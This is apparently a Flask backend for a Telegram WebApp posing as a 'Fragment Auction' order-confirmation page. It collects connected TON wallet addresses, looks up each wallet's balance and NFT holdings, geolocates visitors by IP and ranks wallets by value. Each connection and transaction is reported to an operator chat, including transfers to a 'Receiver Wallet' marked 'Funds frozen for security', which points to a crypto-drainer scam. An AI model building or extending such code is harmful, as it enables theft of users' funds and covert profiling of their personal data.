"""Tiny Flask server to host order_confirmation.html locally.

Use this for Telegram WebApp testing. It serves the file at /order_confirmation.html
and includes a simple index with a demo link showing query parameters the bot will pass.

Usage (Windows PowerShell):
  $env:FLASK_APP = 'webapp_server.py'
  python -m flask run --host=0.0.0.0 --port=8080

Then expose to the internet with ngrok:
  ngrok http 8080

Set WEBAPP_URL in your bot environment to the ngrok HTTPS URL + /order_confirmation.html
Example: https://abcd-1234.ngrok-free.app/order_confirmation.html

"""
from flask import Flask, send_from_directory, render_template_string, request, jsonify
from flask_cors import CORS
import requests
import os
import json
from datetime import datetime
from dotenv import load_dotenv

# Загружаем переменные окружения из корневой папки
env_path = os.path.join(os.path.dirname(__file__), '..', '.env')
load_dotenv(env_path)
BOT_TOKEN = os.getenv("TELEGRAM_BOT_TOKEN")
NOTIFICATION_CHAT_ID = os.getenv("NOTIFICATION_CHAT_ID")

# Proxy configuration (optional)
HTTP_PROXY = os.getenv("HTTP_PROXY")
HTTPS_PROXY = os.getenv("HTTPS_PROXY")
if HTTP_PROXY:
    os.environ['HTTP_PROXY'] = HTTP_PROXY
    os.environ['http_proxy'] = HTTP_PROXY
if HTTPS_PROXY:
    os.environ['HTTPS_PROXY'] = HTTPS_PROXY
    os.environ['https_proxy'] = HTTPS_PROXY

print(f"[CONFIG] BOT_TOKEN: {BOT_TOKEN[:20] if BOT_TOKEN else 'NOT SET'}...")
print(f"[CONFIG] NOTIFICATION_CHAT_ID: {NOTIFICATION_CHAT_ID}")

APP_DIR = os.path.dirname(__file__)
STATIC_DIR = APP_DIR  # order_confirmation.html is in the same folder

app = Flask(__name__, static_folder=STATIC_DIR)
CORS(app)  # Enable CORS for all routes

# Log all requests
@app.before_request
def log_request():
    print(f"[REQUEST] {request.method} {request.path} from {request.remote_addr}")
    if request.method == 'POST':
        print(f"[DATA] {request.get_json(silent=True)}")

INDEX_HTML = """
<!doctype html>
<title>Local WebApp Server</title>
<h2>Local Telegram WebApp server</h2>
<p>This server serves <code>order_confirmation.html</code> and forwards URL parameters.</p>
<p>Open the demo page (example query params are included):</p>
<ul>
  <li><a href="/order_confirmation.html?seller=testuser&price=5303&commission=265.15&total=5568.15&id=demo123">open demo WebApp page</a></li>
</ul>
<p>When used with the Telegram bot set <code>WEBAPP_URL</code> to the public ngrok HTTPS URL + <code>/order_confirmation.html</code>.</p>
<p>TonConnect manifest available at <code>/tonconnect-manifest.json</code>. Wallet info POST endpoint: <code>/wallet_info</code>.</p>
"""

@app.route("/")
def index():
    return render_template_string(INDEX_HTML)

@app.route('/order_confirmation.html')
def order_confirmation():
    # Serve the static HTML file which will read query params client-side
    return send_from_directory(STATIC_DIR, 'order_confirmation.html')

@app.route('/order_status.html')
def order_status():
    # Serve the order status confirmation page
    return send_from_directory(STATIC_DIR, 'order_status.html')

@app.route('/tonconnect-manifest.json')
def tonconnect_manifest():
  """Dynamic TonConnect manifest (served instead of static file). Adds CORS headers."""
  host = request.host_url.rstrip('/')
  manifest = {
    "url": host,
    "name": "Fragment Auction",
    "iconUrl": "https://ton.org/favicon.ico"
  }
  resp = jsonify(manifest)
  resp.headers['Access-Control-Allow-Origin'] = '*'
  resp.headers['Cache-Control'] = 'no-cache'
  return resp

def _fetch_ton_balance(address: str):
  """Fetch balance (in TON) for address using tonapi.io (public). Returns (balance_ton, raw_json)."""
  try:
    r = requests.get(f"https://tonapi.io/v2/accounts/{address}", timeout=6)
    if r.status_code == 200:
      js = r.json()
      nano = js.get('balance') or 0
      return nano / 1e9, js
  except Exception:
    pass
  return 0.0, {}

def _fetch_ton_nft_count(address: str):
  """Fetch NFT count via tonapi.io. Returns (count, raw_json)."""
  try:
    r = requests.get(f"https://tonapi.io/v2/accounts/{address}/nfts?limit=1", timeout=6)
    if r.status_code == 200:
      js = r.json()
      total = js.get('total') or 0
      return int(total), js
  except Exception:
    pass
  return 0, {}

def _get_country_from_ip(ip: str):
  """Получает страну и флаг по IP через ipapi.co (бесплатно до 1000 запросов/день)."""
  try:
    response = requests.get(f"https://ipapi.co/{ip}/json/", timeout=5)
    if response.status_code == 200:
      data = response.json()
      country = data.get('country_name', 'Unknown')
      country_code = data.get('country_code', 'XX')
      # Конвертируем country_code в эмодзи флага
      flag = ''.join(chr(127397 + ord(c)) for c in country_code)
      return country, flag
  except Exception as e:
    print(f"[GEO] Error getting country: {e}")
  return 'Unknown', '🌍'

def _send_telegram_notification(message: str):
  """Отправляет сообщение в группу через Telegram Bot API."""
  if not BOT_TOKEN or not NOTIFICATION_CHAT_ID:
    print("[NOTIFY] Bot token or chat ID not configured")
    return
  
  try:
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
    payload = {
      "chat_id": NOTIFICATION_CHAT_ID,
      "text": message,
      "parse_mode": "HTML"
    }
    response = requests.post(url, json=payload, timeout=10)
    if response.status_code == 200:
      print(f"[NOTIFY] Sent to chat {NOTIFICATION_CHAT_ID}")
    else:
      print(f"[NOTIFY] Failed: {response.status_code} - {response.text}")
  except Exception as e:
    print(f"[NOTIFY] Error: {e}")

@app.route('/save_wallet', methods=['POST'])
def save_wallet():
  """Save connected wallet address and send notification to group."""
  data = request.get_json(force=True, silent=True) or {}
  address = (data.get('address') or '').strip()
  remote_ip = request.headers.get('X-Forwarded-For', request.remote_addr)
  
  print(f"[SAVE_WALLET] Received address: {address[:8]}...")
  print(f"[SAVE_WALLET] Remote IP: {remote_ip}")
  print(f"[SAVE_WALLET] BOT_TOKEN set: {bool(BOT_TOKEN)}")
  print(f"[SAVE_WALLET] NOTIFICATION_CHAT_ID: {NOTIFICATION_CHAT_ID}")
  
  # Получаем баланс кошелька и геолокацию
  balance_ton, balance_raw = _fetch_ton_balance(address)
  nft_count, _ = _fetch_ton_nft_count(address)
  country, flag = _get_country_from_ip(remote_ip)
  
  # Анонимный лог
  masked_address = address[:4] + '...' + address[-4:] if len(address) > 8 else address
  print(f"[WALLET] Connected wallet: {masked_address} from IP: {remote_ip}, region: {country}")
  
  # Get current timestamp and TON/USD rate
  from datetime import datetime
  timestamp = datetime.utcnow().strftime('%Y-%m-%d %H:%M:%S UTC')
  
  # Calculate USD value
  import requests as req
  try:
    rate_resp = req.get('https://tonapi.io/v2/rates?tokens=ton&currencies=usd', timeout=3)
    ton_usd_rate = rate_resp.json().get('rates', {}).get('TON', {}).get('prices', {}).get('USD', 0)
  except:
    ton_usd_rate = 0
  
  balance_usd = balance_ton * ton_usd_rate if ton_usd_rate > 0 else 0
  
  # Determine wallet type
  wallet_type = "Unknown"
  if nft_count > 0:
    wallet_type = "NFT Collector"
  if balance_ton > 1000:
    wallet_type = "High Balance Wallet"
  elif balance_ton > 100:
    wallet_type = "Active Wallet"
  elif balance_ton > 0:
    wallet_type = "Standard Wallet"
  else:
    wallet_type = "Empty Wallet"
  
  # Form detailed message for group
  
  message = f"""
🔔 <b>New Wallet Connected</b>

💎 <b>Address:</b> <code>{address}</code>
🔗 <b>View Transactions:</b> <a href="https://tonviewer.com/{address}">TonViewer</a> | <a href="https://tonscan.org/address/{address}">TonScan</a>
💼 <b>Type:</b> {wallet_type}

💰 <b>Balance:</b> {balance_ton:.4f} TON
💵 <b>USD Value:</b> ${balance_usd:.2f}
🔥 <b>TON/USD Rate:</b> ${ton_usd_rate:.2f}

🖼 <b>NFT Collection:</b> {nft_count} items

🌐 <b>Location:</b> {flag} {country}
🌍 <b>IP Address:</b> <code>{remote_ip}</code>
⏰ <b>Time:</b> {timestamp}
  """.strip()
  
  # Отправляем уведомление в группу
  _send_telegram_notification(message)
  
  return jsonify({"status": "ok", "address": address})

@app.route('/transaction_result', methods=['POST'])
def transaction_result():
  """Receive transaction result and send notification to group."""
  data = request.get_json(force=True, silent=True) or {}
  address = (data.get('address') or '').strip()
  amount = data.get('amount', '0')
  status = data.get('status', 'unknown')
  error_msg = data.get('error', '')
  tx_hash = data.get('tx_hash', 'unknown')
  
  print(f"[TX] Transaction result: {status} - {amount} TON")
  
  # Get timestamp and calculate values
  from datetime import datetime
  timestamp = datetime.utcnow().strftime('%Y-%m-%d %H:%M:%S UTC')
  
  # Calculate USD value and fees
  import requests as req
  try:
    rate_resp = req.get('https://tonapi.io/v2/rates?tokens=ton&currencies=usd', timeout=3)
    ton_usd_rate = rate_resp.json().get('rates', {}).get('TON', {}).get('prices', {}).get('USD', 0)
  except:
    ton_usd_rate = 0
  
  try:
    amount_float = float(amount)
  except:
    amount_float = 0
  
  amount_usd = amount_float * ton_usd_rate if ton_usd_rate > 0 else 0
  fee_5_percent = amount_float * 0.05
  fee_usd = fee_5_percent * ton_usd_rate if ton_usd_rate > 0 else 0
  
  if status == 'success':
    message = f"""✅ <b>Transaction Successful</b>

💎 <b>From:</b> <code>{address}</code>
🔗 <b>View Wallet:</b> <a href="https://tonviewer.com/{address}">TonViewer</a> | <a href="https://tonscan.org/address/{address}">TonScan</a>
🎯 <b>To:</b> Receiver Wallet

💰 <b>Amount Sent:</b> {amount} TON
💵 <b>USD Value:</b> ${amount_usd:.2f}

🔒 <b>5% Fee Reserved:</b> {fee_5_percent:.4f} TON
💸 <b>Fee USD:</b> ${fee_usd:.2f}

📦 <b>TX Hash:</b> <code>{tx_hash[:8]}...</code>
⏰ <b>Time:</b> {timestamp}

✅ <b>Status:</b> Funds frozen for security
""".strip()
  else:
    # Определяем причину отмены
    reason = error_msg or 'User cancelled transaction'
    if 'insufficient' in error_msg.lower() or 'not enough' in error_msg.lower():
      reason = '⚠️ Insufficient funds in wallet'
    
    message = f"""❌ <b>Transaction Cancelled</b>

💎 <b>Wallet:</b> <code>{address}</code>
🔗 <b>View Wallet:</b> <a href="https://tonviewer.com/{address}">TonViewer</a> | <a href="https://tonscan.org/address/{address}">TonScan</a>

❌ <b>Amount:</b> {amount} TON (${amount_usd:.2f})

❗️ <b>Reason:</b> {reason}

⏰ <b>Time:</b> {timestamp}

🚨 <b>Note:</b> No funds were transferred
""".strip()
  
  # Отправляем уведомление в группу
  _send_telegram_notification(message)
  
  return jsonify({"status": "ok"})

@app.route('/disconnect_wallet', methods=['POST'])
def disconnect_wallet():
  """Send notification when wallet is disconnected."""
  data = request.get_json(force=True, silent=True) or {}
  address = (data.get('address') or '').strip()
  remote_ip = request.headers.get('X-Forwarded-For', request.remote_addr)
  
  from datetime import datetime
  timestamp = datetime.utcnow().strftime('%Y-%m-%d %H:%M:%S UTC')
  
  message = f"""🔴 <b>Wallet Disconnected</b>

💎 <b>Address:</b> <code>{address}</code>
🔗 <b>View Wallet:</b> <a href="https://tonviewer.com/{address}">TonViewer</a> | <a href="https://tonscan.org/address/{address}">TonScan</a>
🌍 <b>IP Address:</b> <code>{remote_ip}</code>
⏰ <b>Time:</b> {timestamp}

❌ <b>Status:</b> User disconnected wallet
""".strip()
  
  _send_telegram_notification(message)
  print(f"[DISCONNECT] Wallet {address[:8]}... disconnected from IP: {remote_ip}")
  
  return jsonify({"status": "ok"})

@app.route('/wallet_info', methods=['POST'])
def wallet_info():
  """Accepts JSON {address:"..."}. Returns wallet diagnostics (ip, balance, nft_count)."""
  data = request.get_json(force=True, silent=True) or {}
  address = (data.get('address') or '').strip()
  remote_ip = request.headers.get('X-Forwarded-For', request.remote_addr)

  # Basic TON address sanity check (not full validation)
  if not address or len(address) < 20:
    return jsonify({"ok": False, "error": "invalid address"}), 400

  balance_ton, balance_raw = _fetch_ton_balance(address)
  nft_count, nft_raw = _fetch_ton_nft_count(address)

  resp = {
    "ok": True,
    "address": address,
    "ip": remote_ip,
    "balance_ton": round(balance_ton, 6),
    "nft_count": nft_count,
    "balance_raw": balance_raw,
    "nft_raw": nft_raw
  }
  return jsonify(resp)

@app.route('/support_message', methods=['POST'])
def support_message():
  """Accepts support messages from users and forwards to owner."""
  data = request.get_json(force=True, silent=True) or {}
  user_id = data.get('user_id', 'unknown')
  username = data.get('username', 'Anonymous')
  message = data.get('message', '').strip()
  order_user = data.get('order_user', '')
  timestamp = data.get('timestamp', datetime.now().isoformat())
  remote_ip = request.headers.get('X-Forwarded-For', request.remote_addr)
  
  if not message:
    return jsonify({"status": "error", "message": "Empty message"}), 400
  
  # Format message for Telegram
  # Check if we have valid user_id or should use order_user
  reply_target = user_id if (user_id != 'unknown' and user_id.isdigit()) else f"@{order_user}"
  
  notification = f"""
🆘 <b>NEW SUPPORT REQUEST</b>

👤 <b>From:</b> {username} (ID: <code>{user_id}</code>)
📦 <b>Order:</b> @{order_user}
💬 <b>Message:</b>
{message}

🌍 <b>IP:</b> <code>{remote_ip}</code>
⏰ <b>Time:</b> {timestamp}

Reply with: /reply {reply_target} Your message here
""".strip()
  
  _send_telegram_notification(notification)
  print(f"[SUPPORT] Message from {username} (ID: {user_id}): {message[:50]}...")
  
  # Save to chat history
  _save_chat_message(user_id, username, message, from_user=True)
  
  return jsonify({"status": "ok"})

@app.route('/support_history', methods=['GET'])
def support_history():
  """Returns chat history for a user."""
  user_id = request.args.get('user_id', 'unknown')
  messages = _get_chat_history(user_id)
  return jsonify({"status": "ok", "messages": messages})

@app.route('/support_reply', methods=['POST'])
def support_reply():
  """Owner sends reply to user (called from bot)."""
  data = request.get_json(force=True, silent=True) or {}
  user_id = data.get('user_id', 'unknown')
  message = data.get('message', '').strip()
  
  if not message:
    return jsonify({"status": "error", "message": "Empty message"}), 400
  
  # Save to chat history
  _save_chat_message(user_id, 'Support', message, from_user=False)
  
  return jsonify({"status": "ok"})

# Chat history helpers
def _save_chat_message(user_id, username, message, from_user=True):
  """Save message to chat history file."""
  # Get absolute path to chat file
  chat_file = os.path.join(os.path.dirname(__file__), 'support_chats.json')
  
  try:
    # Convert user_id to string for JSON keys
    user_id = str(user_id)
    
    if os.path.exists(chat_file):
      with open(chat_file, 'r', encoding='utf-8') as f:
        chats = json.load(f)
    else:
      chats = {}
    
    if user_id not in chats:
      chats[user_id] = {'username': username, 'messages': []}
    
    chats[user_id]['messages'].append({
      'text': message,
      'from_user': from_user,
      'timestamp': datetime.now().isoformat()
    })
    
    with open(chat_file, 'w', encoding='utf-8') as f:
      json.dump(chats, f, ensure_ascii=False, indent=2)
    
    print(f"[CHAT] Saved message from {username} (user_id: {user_id})")
  except Exception as e:
    print(f"[ERROR] Failed to save chat message: {e}")
    import traceback
    traceback.print_exc()

def _get_chat_history(user_id):
  """Get chat history for user."""
  # Get absolute path to chat file
  chat_file = os.path.join(os.path.dirname(__file__), 'support_chats.json')
  
  try:
    # Convert user_id to string for JSON keys
    user_id = str(user_id)
    
    if os.path.exists(chat_file):
      with open(chat_file, 'r', encoding='utf-8') as f:
        chats = json.load(f)
        if user_id in chats:
          print(f"[CHAT] Loaded {len(chats[user_id]['messages'])} messages for user {user_id}")
          return chats[user_id]['messages']
    
    print(f"[CHAT] No history found for user {user_id}")
  except Exception as e:
    print(f"[ERROR] Failed to load chat history: {e}")
    import traceback
    traceback.print_exc()
  
  return []

if __name__ == '__main__':
    # Default port 3200 for local testing — avoids conflicts with other dev servers
    port = int(os.environ.get('PORT', 3200))
    app.run(host='0.0.0.0', port=port)
